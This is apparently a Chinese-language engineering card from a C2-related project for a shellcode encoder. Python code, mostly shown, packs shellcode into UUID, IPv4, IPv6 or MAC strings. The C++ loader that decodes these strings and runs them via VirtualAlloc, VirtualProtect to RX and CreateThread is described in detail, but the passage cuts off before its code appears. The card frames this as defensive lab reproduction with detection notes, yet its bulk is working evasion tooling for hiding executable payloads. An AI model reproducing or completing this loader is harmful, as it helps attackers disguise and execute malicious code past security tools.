# Shellcode 编码器：UUID/IPv4/IPv6/MAC 编码与解码加载（R-C2X-184）
语言/运行时：Python 3.10+（编码侧）、C++17（MSVC x64 解码侧） ｜ 平台与架构：Windows 10/11 x64（解码侧）；编码侧跨平台 ｜ 依赖与版本：Python 3.10+ 标准库 `uuid`/`socket`；Windows SDK 10.0.22621、`rpcrt4.lib`、`ws2_32.lib`、MSVC 19.3x（VS 2022 x64 工具集） ｜ 前提与权限：仅自备 shellcode 与隔离靶场自有进程；无需管理员与跨进程权限；`<SHELLCODE_FILE>` 1 B–16 MiB ｜ 动作：Python 补 `\x90` 至块长整数倍 → 按 16/4/16/6 字节切块编码为 UUID/IPv4/IPv6/MAC 文本数组 `<ENCODED_TXT>` → C++ 按行读取并经 `UuidFromStringA`/`RtlIpv4StringToAddressA`/`RtlIpv6StringToAddressA`/自写 6 字节解析还原到 `HeapAlloc` 缓冲 → 校验长度与填充 → `VirtualAlloc(RW)` → `memcpy` → `VirtualProtect(PAGE_EXECUTE_READ)` → `CreateThread` ｜ 占位符：`<CONFIG_FILE>`、`<LOG_LEVEL>`、`<SHELLCODE_FILE>`、`<ENCODED_TXT>` ｜ 证据状态：文档核对

## 用途与边界

本卡对应交接需求 R-C2X-184，给出把自备 shellcode 表示为 UUID、IPv4、IPv6、MAC 文本数组并在 Windows 自有进程内还原执行的完整双文件实现：编码侧 `encode_addresses.py`（Python 3.10+ 标准库），解码侧 `decode_addresses.cpp`（C++17、MSVC x64）。两者通过行式字符串数组文件 `<ENCODED_TXT>` 衔接，首行 `#` 注释记录模式、原始长度、补齐后长度、条数与 SHA-256 前 8 位十六进制，便于解码侧校验长度与尾部填充。

用途是让防守方在隔离靶场复现「可执行字节伪装为地址/UUID 文本」这一类编码机制，确认高熵字符串数组、地址解析 API 调用、RW→RX 页保护翻转与线程创建之间的时序关系，据此建立检测观测。`--selftest` 用确定性测试字节模式做各模式往返校验，不写载荷、不改页保护、不创建线程；正常执行路径只处理自备测试 shellcode，不连网络、不写注册表、不注入第三方进程、不含真实 C2 地址、密钥或凭据。

边界：`UuidFromStringA`、`RtlIpv4StringToAddressA`、`RtlIpv6StringToAddressA` 都是文本到字节的确定性解析，不产生网络包；即使编码结果为合法 IPv4/IPv6 字面量，也不会自动发包。编码不加密、不压缩，字节熵仅由原始载荷决定，因此它只改变表示形式与静态特征，不能替代加密或签名绕过。真机事件采集与规则阈值未在编写环境执行，本文为文档核对。

## 调用链关键约定与易错点

- **切块与补齐**：UUID、IPv6 块长为 16 字节，IPv4 为 4 字节，MAC 为 6 字节；shellcode 先以 `\x90`（NOP）补至块长整数倍。解码侧按头部 `orig` 与 `padded` 校验 `padded == round_up(orig, block)`，并核对 `[orig, padded)` 全为 `0x90`，默认把执行长度裁回 `orig`，避免尾部 `\x90` 滑入执行流影响入口定位与调试；`--keep-padding` 可保留补齐长度用于对比观察。
- **UUID 写入与释放**：`UuidFromStringA(RPC_CSTR, UUID*)` 的第二个参数就是 16 字节输出缓冲区，直接写入调用方 `HeapAlloc` 内存；它不需要也不应搭配 `RpcStringFreeA`——后者只用于释放 `UuidToStringA` 分配的 RPC 字符串。非法文本返回 `RPC_S_INVALID_UUID`（1769，0x6E9），解码侧按 `E_VERIFY` 退出 3。
- **IPv4/IPv6 解析**：优先动态解析 `ntdll!RtlIpv4StringToAddressA`（`Strict=TRUE`，`Terminator` 指向串尾以确认无尾随字符）与 `RtlIpv6StringToAddressA`（无 `Strict` 参数，同样校验 `Terminator`），输出 `in_addr`/`in6_addr` 后 `memcpy` 到目标偏移；导出不可用时回退到自写解析（等价 `inet_pton`，支持 IPv6 `::` 压缩形式）。IPv6 文本允许压缩形式，例如 `::1` 只有 8 个字符却仍还原为 16 字节；若按冒号切分假定恒为 8 组 4 位十六进制，会得到长度不等的结果并破坏后续块对齐。
- **MAC 解析**：标准库无对应 Win32 文本转 6 字节 API，自写严格解析：恰好 6 组、每组 2 位十六进制、以 `:` 分隔，输出 6 字节；`aa:bb:cc:dd:ee:ff` 中的字节序与编码侧逐字节一致，不做网络字节序转换。
- **缓冲与执行**：还原缓冲来自 `HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, padded)`；执行前另用 `VirtualAlloc(NULL, execLen, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE)` 分配私有页并 `memcpy`，随后 `VirtualProtect(exec, execLen, PAGE_EXECUTE_READ, &old)` 转 RX，最后 `CreateThread` 启动并 `WaitForSingleObject` 等待。跨进程变体才会触发 Sysmon 8，本卡只在当前进程内创建线程。
- **四层配置与错误码**：命令行 > `CSKF_<NAME>` 环境变量 > JSON 字段 > 编译期默认宏；退出码只用 0（`E_OK`）、1（`E_ARG`/`E_NOT_FOUND`）、2（`E_INTERNAL`/`E_TIMEOUT`）、3（`E_JSON`/`E_VERIFY`/`E_FRAME`）、4（`E_PERM`），JSON Lines 日志字段与脱敏遵循 [公共约定](../../../../../项目文档/代码卡组装/公共约定.md) 第 4、5 节。

## 配置、占位符与日志

本卡两个程序共用同一份 `cskf.json`，只列本卡实际用到的占位符。`<ENCODED_TXT>` 为本卡新增占位符，按 D02 第 2.1 节规则命名并接入四层注入：`encoded_txt` / `CSKF_ENCODED_TXT` / `CSKF_ENCODED_TXT_DEFAULT`。

| 占位符 | 类型 | 默认值 | 取值范围与格式 | JSON 字段 | 环境变量 | 编译期宏 |
| --- | --- | --- | --- | --- | --- | --- |
| `<CONFIG_FILE>` | path | `./cskf.json` | UTF-8 JSON 对象，≤1 MiB；入口路径由 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT` 解析；显式指定但不存在按 `E_ARG` 退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` |
| `<LOG_LEVEL>` | enum | `INFO` | `DEBUG`、`INFO`、`WARN`、`ERROR`；低于该级别的日志不写 | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` |
| `<SHELLCODE_FILE>` | path | `./payload/shellcode.bin` | 原始字节文件，1 B–16 MiB；仅自备测试载荷，不提交二进制 | `shellcode_file` | `CSKF_SHELLCODE_FILE` | `CSKF_SHELLCODE_FILE_DEFAULT` |
| `<ENCODED_TXT>` | path | `./out/encoded.txt` | UTF-8 无 BOM 行式字符串数组，≤260 字符；首行 `#` 头部，其余每行一条编码文本；相对路径基于当前工作目录，不得用 `..` 越出工作目录 | `encoded_txt` | `CSKF_ENCODED_TXT` | `CSKF_ENCODED_TXT_DEFAULT` |

示例 JSON 配置（`cskf.json`，合法 JSON，可用 `jq -e . cskf.json >/dev/null` 校验；不含真实凭据与载荷）：

```json
{
  "shellcode_file": "./payload/shellcode.bin",
  "encoded_txt": "./out/encoded.txt",
  "log_level": "INFO"
}
```
条件：编码侧读取全部三个字段；解码侧读取 `encoded_txt`、`log_level`，忽略 `shellcode_file`；显式 `--config` 路径不存在退出 1（`E_ARG`），JSON 语法错误、BOM、非 UTF-8、重复键或顶层非对象退出 3（`E_JSON`），拒绝访问退出 4（`E_PERM`）。
检测/噪声：配置文件本身只产生普通文件读取（Sysmon 11 在启用 FileRead 时可见）；`config.loaded` 只记合并后的级别/模式，`config.unknown_field` 只记未知字段数量，不输出配置原文、字段名、载荷内容或绝对路径。

示例 JSONL 日志（每行一个完整对象，UTF-8 无 BOM，行尾 `\n`，`component` 统一为 `addrcodec`；`msg` 不写完整载荷，只记长度与摘要前 8 位）：

```jsonl
{"ts":"2026-12-23T08:00:00.123Z","level":"INFO","component":"addrcodec","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: mode=uuid log_level=INFO"}
{"ts":"2026-12-23T08:00:00.256Z","level":"INFO","component":"addrcodec","event":"encoded.written","session_id":"","task_id":"","rc":0,"msg":"encoded array written: mode=uuid lines=64","bytes":256}
{"ts":"2026-12-23T08:00:01.104Z","level":"INFO","component":"addrcodec","event":"page.protected","session_id":"","task_id":"","rc":0,"msg":"private page RW->RX before thread creation","bytes":240}
{"ts":"2026-12-23T08:00:01.120Z","level":"ERROR","component":"addrcodec","event":"fatal","session_id":"","task_id":"","rc":3,"msg":"aborted","err":"E_VERIFY: UuidFromStringA failed with RPC_S_INVALID_UUID (1769) at line 5"}
```
条件：固定字段 `ts`/`level`/`component`/`event`/`session_id`/`task_id`/`rc`/`msg` 每行必出；`session_id` 与 `task_id` 本卡无 C2 会话上下文，恒为 `""`；`err` 仅在失败行出现，不写原文编码串或 shellcode 字节。
检测/噪声：日志为程序自身向 `stderr` 写出的可迁移观测辅助，不等同 EDR/系统遥测；真实检测以 `<ENCODED_TXT>` 文件内容、API 调用、页保护翻转与线程创建事件为准。

| 退出码 | 含义 | 本卡覆盖短码 |
| --- | --- | --- |
| 0 | 成功 | `E_OK` |
| 1 | 参数错误、显式配置缺失、路径越界或必填项缺失 | `E_ARG`、`E_NOT_FOUND` |
| 2 | 未预期异常兜底或自建线程等待超时 | `E_INTERNAL`、`E_TIMEOUT` |
| 3 | JSON 非法、编码/解析/长度/填充校验失败 | `E_JSON`、`E_VERIFY`、`E_FRAME` |
| 4 | 文件、目录或内存页访问被拒 | `E_PERM` |

构建：`python -m py_compile encode_addresses.py`；`cl /nologo /std:c++17 /EHsc /O2 /D_CRT_SECURE_NO_WARNINGS /DCSKF_ENCODED_TXT_DEFAULT=\"./out/encoded.txt\" decode_addresses.cpp /Fe:decode_addresses.exe /link rpcrt4.lib ws2_32.lib`（Windows SDK 10.0.22621、MSVC 19.3x x64）
校验：`python encode_addresses.py --selftest`；`decode_addresses.exe --selftest`（均只做确定性往返与配置校验，不写 `<ENCODED_TXT>`、不改页保护、不创建线程）

## 代码单元

### 1. 编码侧：文件头、常量与日志

本段定义 `encode_addresses.py` 的导入、模式块长表、D02 退出码与日志级别，以及受控异常与 JSON Lines 日志函数。所有日志固定字段完整输出，`msg` 不承载载荷字节与绝对路径。

```python
# encode_addresses.py 第 1/6 段：文件头、常量、受控错误与 JSON Lines 日志
"""将自备 shellcode 编码为 UUID/IPv4/IPv6/MAC 行式字符串数组（离线教学用）。"""

import datetime
import hashlib
import json
import os
import re
import socket
import sys
import uuid
from typing import Any, Dict, List, Tuple

EXIT_OK, EXIT_ARG, EXIT_INTERNAL, EXIT_VERIFY, EXIT_PERM = 0, 1, 2, 3, 4
LOG_LEVELS = {"DEBUG": 10, "INFO": 20, "WARN": 30, "ERROR": 40}  # D02 第 4 节级别
COMPONENT = "addrcodec"  # 同卡 Python 与 C++ 两侧日志保持同一组件短名
MAX_CONFIG_BYTES = 1024 * 1024  # D02 第 2.4 节：配置文件 ≤1 MiB
MAX_SHELLCODE_BYTES = 16 * 1024 * 1024  # D02 第 2.4 节：原始载荷 1 B–16 MiB
MAX_PATH_CHARS = 260  # D02 第 2.1 节：path 类型长度上限
MODES = {"uuid": 16, "ipv4": 4, "ipv6": 16, "mac": 6}  # 模式到切块字节数
DEFAULT_CONFIG = "./cskf.json"
DEFAULT_SHELLCODE_FILE = "./payload/shellcode.bin"
DEFAULT_ENCODED_TXT = "./out/encoded.txt"
DEFAULT_LOG_LEVEL = "INFO"
DEFAULT_MODE = "uuid"
# 头部注释是解码侧校验长度与填充的唯一元信息来源，字段顺序固定
HEADER_RE = re.compile(
    r"^# mode=(?P<mode>uuid|ipv4|ipv6|mac) orig=(?P<orig>\d+) "
    r"padded=(?P<padded>\d+) count=(?P<count>\d+) sha256=(?P<sha256>[0-9a-f]{8})$"
)
# 四类编码文本的严格形态，防止生成无法被 Win32 解析的字符串
FORMAT_RE = {
    "uuid": re.compile(r"^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$"),
    "ipv4": re.compile(r"^(?:\d{1,3}\.){3}\d{1,3}$"),
    "ipv6": re.compile(r"^[0-9a-fA-F:]+$"),
    "mac": re.compile(r"^[0-9a-f]{2}(?::[0-9a-f]{2}){5}$"),
}


class CodecError(Exception):
    """受控业务错误：携带 D02 退出码、短码与单行原因，供 main 统一记 fatal。"""

    def __init__(self, code: int, short: str, detail: str) -> None:
        # 退出码固定 0–4；detail 不得包含载荷字节、令牌与绝对路径
        super().__init__(detail)
        self.code = code
        self.short = short
        self.detail = detail


def utc_now() -> str:
    """返回 RFC 3339 UTC 毫秒时间戳，带 Z 后缀，用于 JSONL 的 ts 字段。"""
    # 使用 UTC 而非本地时区，避免跨时区样本日志无法对齐
    return datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"


def emit_log(level: str, event: str, rc: int, msg: str, err: str = "",
             count: int = 0, min_level: str = DEFAULT_LOG_LEVEL,
             stream: Any = sys.stderr) -> None:
    """写一条 D02 JSON Lines 日志；级别低于 min_level 时丢弃，不抛异常。"""
    # 级别过滤在序列化前完成，避免无意义拼接；非法级别回退 INFO
    if LOG_LEVELS.get(level, 20) < LOG_LEVELS.get(min_level, 20):
        return
    # 固定字段每行必出；本卡无 C2 会话上下文，session_id/task_id 恒为空串
    row: Dict[str, Any] = {
        "ts": utc_now(), "level": level, "component": COMPONENT,
        "event": event, "session_id": "", "task_id": "",
        "rc": rc, "msg": msg.replace("\n", " ")[:256],
    }
    if err:
        row["err"] = err[:256]  # 失败行才带短码原因，长度受限
    if count:
        row["bytes"] = count  # 只记本次读写的载荷长度，不记原文
    # 单条 ≤4 KiB：本卡字段均为短串，json.dumps 默认不缩进
    try:
        stream.write(json.dumps(row, ensure_ascii=False, separators=(",", ":")) + "\n")
        stream.flush()
    except OSError:
        pass  # stderr 不可写时不影响主流程，不把日志故障伪装成编码失败
```
条件：见卡头前提；本段仅标准库，无文件与网络副作用；`emit_log` 若 `stderr` 不可写则静默跳过。
检测/噪声：无独立行为，随主流程（配置加载、编码写入、自检）触发；日志的 `component` 固定 `addrcodec`。

### 2. 编码侧：命令行解析与严格 JSON 加载

本段实现 `--config`、`--mode`、`--shellcode-file`、`--encoded-txt`、`--log-level`、`--selftest`、`--help` 的解析，以及拒绝 BOM、非 UTF-8、重复键、`NaN`/`Infinity`、超 1 MiB 与顶层非对象的 JSON 读取。任何参数错误按 `E_ARG` 退出 1，JSON 问题按 `E_JSON` 退出 3。

```python
# encode_addresses.py 第 2/6 段：命令行解析与严格 JSON 配置加载
def parse_args(argv: List[str]) -> Dict[str, Any]:
    """解析白名单命令行选项，返回选项字典；未知选项或缺值抛 E_ARG(1)。"""
    # D02 第 3.2 节：命令行层优先级最高，未给出的键用 None 表示“未设置”
    opts: Dict[str, Any] = {"config": None, "mode": None, "shellcode_file": None,
                            "encoded_txt": None, "log_level": None,
                            "selftest": False, "help": False}
    value_keys = {"--config": "config", "--mode": "mode",
                  "--shellcode-file": "shellcode_file", "--encoded-txt": "encoded_txt",
                  "--log-level": "log_level"}
    i = 0
    while i < len(argv):
        # 仅接受 --key value 形态，不解析短选项与 --key=value，减少歧义
        token = argv[i]
        if token == "--help":
            opts["help"] = True
        elif token == "--selftest":
            opts["selftest"] = True
        elif token in value_keys:
            # 缺值或下一个 token 又是选项时立即报错，不把选项名当成路径
            if i + 1 >= len(argv) or argv[i + 1].startswith("--"):
                raise CodecError(EXIT_ARG, "E_ARG", f"missing value for {token}")
            opts[value_keys[token]] = argv[i + 1]
            i += 1
        else:
            raise CodecError(EXIT_ARG, "E_ARG", f"unknown argument: {token}")
        i += 1
    return opts


def reject_duplicate_keys(pairs: List[Tuple[str, Any]]) -> Dict[str, Any]:
    """作为 json.loads 的 object_pairs_hook，拒绝重复键并返回普通字典。"""
    # D02 第 5.2 节：重复键归 E_JSON(3)，避免同名字段后出现覆盖前值
    result: Dict[str, Any] = {}
    for key, val in pairs:
        if key in result:
            raise CodecError(EXIT_VERIFY, "E_JSON", f"duplicate key: {key}")
        result[key] = val
    return result


def constant_reject(token: str) -> Any:
    """禁止 JSON 中的 NaN/Infinity 扩展字面量（RFC 8259 不接受）。"""
    # Python 默认允许这些非标准常量，显式拒绝保证与其他语言解码一致
    raise CodecError(EXIT_VERIFY, "E_JSON", f"invalid JSON constant: {token}")


def load_json_object(path: str, explicit: bool) -> Dict[str, Any]:
    """读取并解析 JSON 配置文件；返回顶层对象，缺失默认路径时返回空字典。"""
    # 显式 --config 不存在按 E_ARG(1)，默认路径不存在则跳过文件层继续
    if not os.path.exists(path):
        if explicit:
            raise CodecError(EXIT_ARG, "E_ARG", "explicit config file not found")
        return {}
    try:
        with open(path, "rb") as fh:
            raw = fh.read(MAX_CONFIG_BYTES + 1)
    except OSError as exc:
        # Windows 上的共享冲突或 ACL 拒绝统一归 E_PERM(4)
        raise CodecError(EXIT_PERM, "E_PERM", f"config read denied: {type(exc).__name__}")
    if len(raw) > MAX_CONFIG_BYTES:
        raise CodecError(EXIT_VERIFY, "E_JSON", "config exceeds 1 MiB")
    if raw.startswith(b"\xef\xbb\xbf"):
        raise CodecError(EXIT_VERIFY, "E_JSON", "UTF-8 BOM is not allowed")
    try:
        text = raw.decode("utf-8")
    except UnicodeDecodeError as exc:
        raise CodecError(EXIT_VERIFY, "E_JSON", f"non-UTF-8 config at byte {exc.start}")
    # parse_constant 与 object_pairs_hook 把非标准 JSON 统一映射为 E_JSON
    try:
        obj = json.loads(text, object_pairs_hook=reject_duplicate_keys,
                         parse_constant=constant_reject)
    except CodecError:
        raise
    except (ValueError, RecursionError) as exc:
        raise CodecError(EXIT_VERIFY, "E_JSON", f"invalid JSON syntax: {type(exc).__name__}")
    if not isinstance(obj, dict):
        raise CodecError(EXIT_VERIFY, "E_JSON", "top-level JSON must be an object")
    return obj


def usage() -> None:
    """打印用法到 stdout，不读取配置、不产生日志。"""
    # 用法文本只列本卡实际参数，不写真实路径与地址
    print("usage: encode_addresses.py [--config <path>] [--mode uuid|ipv4|ipv6|mac] "
          "[--shellcode-file <path>] [--encoded-txt <path>] [--log-level LEVEL] "
          "[--selftest] [--help]")
```
条件：见卡头前提；`--help` 不读配置、不写文件；JSON 校验含重复键、BOM 与非标准常量检查。
检测/噪声：无独立行为，随主流程触发；错误仅写 `fatal` 日志与 `stderr` 短码，不输出配置原文。

### 3. 编码侧：四层配置合并与校验

本段按 D02 第 3.2 节合并命令行、`CSKF_*` 环境变量、JSON 字段与编译期默认宏，再校验模式、日志级别与路径约束（不含 `..` 越界、长度 ≤260），未知字段仅记一次 `WARN` 且不打印字段值。

```python
# encode_addresses.py 第 3/6 段：四层配置合并与取值校验
KNOWN_FIELDS = {"shellcode_file", "encoded_txt", "log_level"}  # 编码侧读取的 JSON 字段


def env_or(key: str, fallback: str) -> str:
    """读取 CSKF_<NAME> 环境变量；未设置或空串时回退编译期默认宏值。"""
    # 空串视为未设置，避免环境变量留空覆盖 JSON 与默认层
    val = os.environ.get(key)
    return val if val else fallback


def validate_path(value: Any, field: str) -> str:
    """校验 path 类型：字符串、≤260 字符、不以 .. 越出当前工作目录。"""
    # 绝对路径原样使用；相对路径禁止通过 .. 逃逸到工作目录之外
    if not isinstance(value, str) or not value or len(value) > MAX_PATH_CHARS:
        raise CodecError(EXIT_ARG, "E_ARG", f"{field}: invalid path type or length")
    if "\x00" in value:
        raise CodecError(EXIT_ARG, "E_ARG", f"{field}: NUL byte in path")
    if not os.path.isabs(value):
        # 用 normalized 拆分逐段检查，拒绝任何 .. 目录段
        normalized = os.path.normpath(value).replace("\\", "/")
        if ".." in normalized.split("/"):
            raise CodecError(EXIT_ARG, "E_ARG", f"{field}: path escapes cwd")
    return value


def merge_and_validate(opts: Dict[str, Any], cfg: Dict[str, Any]) -> Dict[str, Any]:
    """按 CLI > 环境变量 > JSON > 编译默认合并并校验；返回最终配置字典。"""
    # 未知字段按 D02 第 3.1 节记一次 WARN，不输出字段名与字段值
    unknown = [k for k in cfg if k not in KNOWN_FIELDS]
    if unknown:
        print(f"warn: {len(unknown)} unknown config field(s) ignored", file=sys.stderr)
    for key in KNOWN_FIELDS:
        # 字段类型不符（应为字符串却给数字/对象）归 E_VERIFY(3)
        if key in cfg and not isinstance(cfg[key], str):
            raise CodecError(EXIT_VERIFY, "E_VERIFY", f"{key}: expected string")
    # 逐字段执行四层合并，命令行与环境变量均非空时才覆盖下一层
    shellcode = (opts["shellcode_file"]
                 or env_or("CSKF_SHELLCODE_FILE",
                           cfg.get("shellcode_file", DEFAULT_SHELLCODE_FILE)))
    encoded = (opts["encoded_txt"]
               or env_or("CSKF_ENCODED_TXT", cfg.get("encoded_txt", DEFAULT_ENCODED_TXT)))
    log_level = (opts["log_level"]
                 or env_or("CSKF_LOG_LEVEL", cfg.get("log_level", DEFAULT_LOG_LEVEL)))
    # 模式没有对应 D02 通用占位符，作为本卡 CLI 选项与环境变量提供
    env_mode = os.environ.get("CSKF_ENCODE_MODE")
    mode = opts["mode"] or env_mode or DEFAULT_MODE
    if mode not in MODES:
        raise CodecError(EXIT_ARG, "E_ARG", "mode must be uuid|ipv4|ipv6|mac")
    if log_level not in LOG_LEVELS:
        raise CodecError(EXIT_ARG, "E_ARG", "log_level must be DEBUG|INFO|WARN|ERROR")
    # 校验合并后的路径，返回可直接用于文件 IO 的最终值
    return {"mode": mode, "log_level": log_level,
            "shellcode_file": validate_path(shellcode, "shellcode_file"),
            "encoded_txt": validate_path(encoded, "encoded_txt")}


def resolve_config_path(opts: Dict[str, Any]) -> Tuple[str, bool]:
    """返回 (配置路径, 是否显式指定)，优先级 --config > CSKF_CONFIG > 默认。"""
    # 显式指定但不存在按 E_ARG(1)，默认路径不存在时跳过 JSON 层
    cli = opts["config"]
    if cli:
        return validate_path(cli, "config"), True
    env = os.environ.get("CSKF_CONFIG")
    if env:
        return validate_path(env, "config"), True
    return DEFAULT_CONFIG, False
```
条件：见卡头前提；`CSKF_ENCODE_MODE` 为本卡局部环境变量，仅覆盖编码模式，不对应独立占位符。
检测/噪声：无独立行为，随主流程触发；未知字段的 `WARN` 只写数量，避免泄漏配置内容。

### 4. 编码侧：补齐与四种地址文本编码

本段把原始字节补 `\x90` 至块长整数倍，逐块调用 `uuid.UUID(bytes=chunk)`、`socket.inet_ntoa`、`socket.inet_ntop(AF_INET6, ...)` 或 `':'.join('%02x' % b ...)`，并生成供解码侧核对的 `#` 头部。每类输出均用形态正则自检，避免写出无法被 Win32 解析的文本。

```python
# encode_addresses.py 第 4/6 段：NOP 补齐、四种地址文本编码与头部生成
def pad_shellcode(data: bytes, block: int) -> bytes:
    """用 0x90 把原始字节补到 block 的整数倍；输入为空或超限按 E_ARG/E_VERIFY 拒绝。"""
    # D02 第 2.4 节：<SHELLCODE_FILE> 允许 1 B–16 MiB，空文件属于参数错误
    if not data:
        raise CodecError(EXIT_ARG, "E_ARG", "shellcode file is empty")
    if len(data) > MAX_SHELLCODE_BYTES:
        raise CodecError(EXIT_VERIFY, "E_FRAME", "shellcode exceeds 16 MiB")
    # 余数非零时补齐 (block - 余数) 个 NOP；恰好整除时不追加任何字节
    rem = len(data) % block
    return data + (b"\x90" * (block - rem) if rem else b"")


def encode_chunk(chunk: bytes, mode: str) -> str:
    """把单个定长块编码为一行地址/UUID文本；长度不符或格式异常抛 E_VERIFY。"""
    # 块长先核对，防止调用 socket.inet_ntoa 时抛底层 OSError 泄漏细节
    if len(chunk) != MODES[mode]:
        raise CodecError(EXIT_VERIFY, "E_FRAME", f"chunk length {len(chunk)} != {MODES[mode]}")
    if mode == "uuid":
        # uuid.UUID(bytes=chunk) 按 RFC 4122 字节序输出 8-4-4-4-12 小写形式
        text = str(uuid.UUID(bytes=chunk))
    elif mode == "ipv4":
        # inet_ntoa 把 4 字节转点分十进制；原样保留含 0 与 255 的字节
        text = socket.inet_ntoa(chunk)
    elif mode == "ipv6":
        # inet_ntop 输出规范化（可能含 :: 压缩）IPv6 文本，解码侧须兼容压缩形式
        text = socket.inet_ntop(socket.AF_INET6, chunk)
    else:
        # MAC 逐字节两位小写十六进制，以冒号分隔，不做网络字节序变换
        text = ":".join("%02x" % b for b in chunk)
    # 形态自检：四类文本都必须匹配严格正则，否则拒绝写出不可用数组
    if not FORMAT_RE[mode].match(text):
        raise CodecError(EXIT_VERIFY, "E_VERIFY", f"encoded text failed {mode} format check")
    return text


def encode_bytes(data: bytes, mode: str) -> Tuple[List[str], int, int]:
    """返回 (完整行列表, 原始长度, 补齐后长度)；行列表第 0 行为元信息头。"""
    # 先补齐再按块长切片，保证每条编码文本都还原出完整定长块
    block = MODES[mode]
    padded = pad_shellcode(data, block)
    lines: List[str] = []
    # 分块循环：步长为 block，末尾块必然对齐，不会留下残块
    for off in range(0, len(padded), block):
        lines.append(encode_chunk(padded[off:off + block], mode))
    # 摘要前 8 位十六进制仅供靶场对齐日志，不写入完整载荷哈希以控制信息量
    digest = hashlib.sha256(data).hexdigest()[:8]
    header = (f"# mode={mode} orig={len(data)} padded={len(padded)} "
              f"count={len(lines)} sha256={digest}")
    # 头部与编码行构成行式字符串数组；解码侧按行读取并跳过 # 注释行
    return [header] + lines, len(data), len(padded)


def decode_text_for_selftest(text: str, mode: str) -> bytes:
    """仅用于 --selftest 的 Python 侧逆变换，验证四类文本能无损还原为定长块。"""
    # 逆变换使用标准库，不依赖 Windows API，便于跨平台离线自检
    if mode == "uuid":
        return uuid.UUID(text).bytes
    if mode == "ipv4":
        return socket.inet_aton(text)
    if mode == "ipv6":
        return socket.inet_pton(socket.AF_INET6, text)
    # MAC 先按冒号拆为 6 组，再逐组还原为单个字节
    parts = text.split(":")
    if len(parts) != 6:
        raise CodecError(EXIT_VERIFY, "E_VERIFY", "selftest: MAC group count != 6")
    return bytes(int(p, 16) for p in parts)
```
条件：见卡头前提；`uuid`/`ipv4`/`ipv6`/`mac` 四种模式都要求输入 1 B–16 MiB，补齐后按块长整除。
检测/噪声：无独立行为，随 `<ENCODED_TXT>` 写入触发；`<ENCODED_TXT>` 将出现大量高熵 UUID/IPv6 文本字符串数组。

### 5. 编码侧：输出文件写入与离线自检

本段创建父目录、以 UTF-8 无 BOM 与 LF 行尾写出 `<ENCODED_TXT>`，并提供 `--selftest`：用确定性字节模式覆盖各模式与多种长度边界，验证补齐、头部字段和逐块往返还原，全程不写文件、不改内存保护。

```python
# encode_addresses.py 第 5/6 段：输出文件写入与离线自检
def write_encoded_file(path: str, lines: List[str]) -> None:
    """把行式数组写入 <ENCODED_TXT>；自动创建父目录，失败按 E_ARG/E_PERM 退出。"""
    # 父目录不存在时先创建，避免把目录缺失误报成文件权限错误
    parent = os.path.dirname(path)
    if parent:
        try:
            os.makedirs(parent, exist_ok=True)
        except OSError as exc:
            raise CodecError(EXIT_PERM, "E_PERM", f"mkdir denied: {type(exc).__name__}")
    # 显式 LF 行尾、UTF-8 无 BOM；与 C++ 侧 getline 按行读取一致
    try:
        with open(path, "w", encoding="utf-8", newline="\n") as fh:
            fh.write("\n".join(lines) + "\n")
    except OSError as exc:
        raise CodecError(EXIT_PERM, "E_PERM", f"encoded file write denied: {type(exc).__name__}")


def run_selftest() -> None:
    """对四种模式做确定性往返校验；不写任何文件、不分配可执行内存。"""
    # 覆盖 0..255 全字节值，可暴露 0x00、0xff 与高位字节在文本化中的丢失
    pattern = bytes(range(256))
    cases = [1, 3, 4, 5, 6, 15, 16, 17, 63, 256]
    checked = 0
    for mode, block in MODES.items():
        for size in cases:
            # 每轮截取不同起点，使各模式都能碰到非对齐长度与多种字节组合
            data = pattern[(size * 7) % 256:(size * 7) % 256 + size]
            lines, orig, padded = encode_bytes(data, mode)
            # 头部字段必须与补齐规则、条数一致
            if not HEADER_RE.match(lines[0]):
                raise CodecError(EXIT_VERIFY, "E_VERIFY", "selftest: bad header")
            if orig != size or padded != ((size + block - 1) // block) * block:
                raise CodecError(EXIT_VERIFY, "E_VERIFY", "selftest: padding length mismatch")
            if len(lines) - 1 != padded // block:
                raise CodecError(EXIT_VERIFY, "E_VERIFY", "selftest: line count mismatch")
            # 校验 [orig, padded) 全为 0x90，这是解码侧裁剪执行长度的依据
            rebuilt_all = b"".join(decode_text_for_selftest(t, mode) for t in lines[1:])
            if rebuilt_all[orig:] != b"\x90" * (padded - orig):
                raise CodecError(EXIT_VERIFY, "E_VERIFY", "selftest: padding bytes not NOP")
            # 校验裁剪回 orig 后与原始输入逐字节一致
            if rebuilt_all[:orig] != data:
                raise CodecError(EXIT_VERIFY, "E_VERIFY", "selftest: round-trip mismatch")
            checked += 1
    # 再核对严格 JSON 加载拒绝 BOM、重复键与非对象顶层
    for bad in [b"\xef\xbb\xbf{}", b'{"a":1,"a":2}', b"[]", b'{"x":NaN}', b"{bad"]:
        temp = os.path.join(os.path.dirname(__file__), ".cskf-selftest.json")
        try:
            with open(temp, "wb") as fh:
                fh.write(bad)
            try:
                load_json_object(temp, True)
            except CodecError as exc:
                if exc.short != "E_JSON":
                    raise CodecError(EXIT_VERIFY, "E_VERIFY", "selftest: wrong JSON short code")
            else:
                raise CodecError(EXIT_VERIFY, "E_VERIFY", "selftest: invalid JSON accepted")
        finally:
            # 自检创建的临时文件必须删除，避免把测试配置留在工作目录
            if os.path.exists(temp):
                os.remove(temp)
    print(f"encoder self-test ok: modes=4 cases={len(cases)} roundtrips={checked} "
          f"json_rejects=5 no_payload_written=1")
```
条件：见卡头前提；`--selftest` 只创建并删除自身临时 JSON 校验文件，不生成 `<ENCODED_TXT>`。
检测/噪声：无独立行为，随 `--selftest` 触发；若启用 Sysmon 11（FileCreate/FileDelete）可见临时 `.cskf-selftest.json` 的短生命周期创建与删除。

### 6. 编码侧：主流程编排与异常兜底

本段读取 `<SHELLCODE_FILE>`，执行补齐与模式编码，写出 `<ENCODED_TXT>` 并记 `encoded.written`；所有受控错误统一映射为 D02 退出码与短码，不输出载荷原文。

```python
# encode_addresses.py 第 6/6 段：主流程编排与异常兜底
def run(argv: List[str]) -> int:
